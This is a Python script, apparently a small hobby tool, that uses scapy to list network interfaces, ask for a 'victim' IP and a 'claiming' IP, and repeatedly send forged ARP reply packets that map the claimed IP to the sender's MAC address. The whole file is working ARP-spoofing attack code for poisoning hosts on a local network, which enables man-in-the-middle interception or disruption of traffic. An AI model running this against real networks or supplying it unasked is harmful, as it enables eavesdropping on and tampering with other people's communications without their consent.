
import sys

from scapy.all import ARP, getmacbyip, get_if_hwaddr ,  Ether, sendp
from InterfaceDetector import InterfaceDetector


def get_mac(ip):
    mac = getmacbyip(ip)

    if mac is None:
        print(f"[-] Could not find MAC address for IP: {ip}")
        return None

    return mac


def build_arp_packet(selected_interface, dest_ip, src_ip):

    dest_mac = get_mac(dest_ip)

    if dest_mac is None:
        return None

    source_mac = get_if_hwaddr(selected_interface)

    arp_packet = (
        Ether (dst=dest_mac) / 
        ARP(
        op=2,
        pdst=dest_ip,
        hwdst=dest_mac,
        psrc=src_ip,
        hwsrc=source_mac
        )
    )

    return arp_packet


def ARPSpoofer():

    interfaces = InterfaceDetector()

    if not interfaces:
        print("[!] No usable network interfaces found.")
        return

    print("\nAvailable Network Interfaces:\n")

    for index, iface in enumerate(interfaces, start=1):
        print(f"[{index}] {iface['name']}")
        print(f"    IP:  {iface['ip']}")
        print(f"    MAC: {iface['mac']}\n")

    try:
        choice = int(input("[?] Choose an interface: "))

        if choice < 1 or choice > len(interfaces):
            print("[!] Invalid interface selection.")
            return

    except ValueError:
        print("[!] Please enter a valid number.")
        return

    selected_interface = interfaces[choice - 1]["name"]

    print(f"\n[+] Selected: {selected_interface}")

    victim_ip = input("[?] Enter destination IP: ")
    claiming_ip = input("[?] Enter claiming IP: ")

    print("\n[+] Configuration:")
    print(f"Interface:   {selected_interface}")
    print(f"Victim IP:   {victim_ip}")
    print(f"Claiming IP: {claiming_ip}")

    result = build_arp_packet(
        selected_interface,
        victim_ip,
        claiming_ip
    )
    
    if result is not None:
        print("\n[+] ARP packet constructed successfully:")
        
        return result , selected_interface
        

def main():
    try:

        constructed_packet, selected_interface = ARPSpoofer()
    except Exception as e:
            print("[!] Error constructing ARP packet:", e)

    while True:
        user_input = input("\n[?] Do you want to send another ARP packet? (y/n): ").strip().lower()
        if user_input == 'y':
            sendp(constructed_packet, iface=selected_interface, verbose=False)  
            print(constructed_packet['ARP'].summary())  
            print("[+] ARP packet sent successfully.")
            
        elif user_input == 'n':
            print("[+] Exiting the program.")
            sys.exit(0)
        else:
            print("[!] Invalid input. Please enter 'y' or 'n'.")


if __name__ == "__main__":
    main()
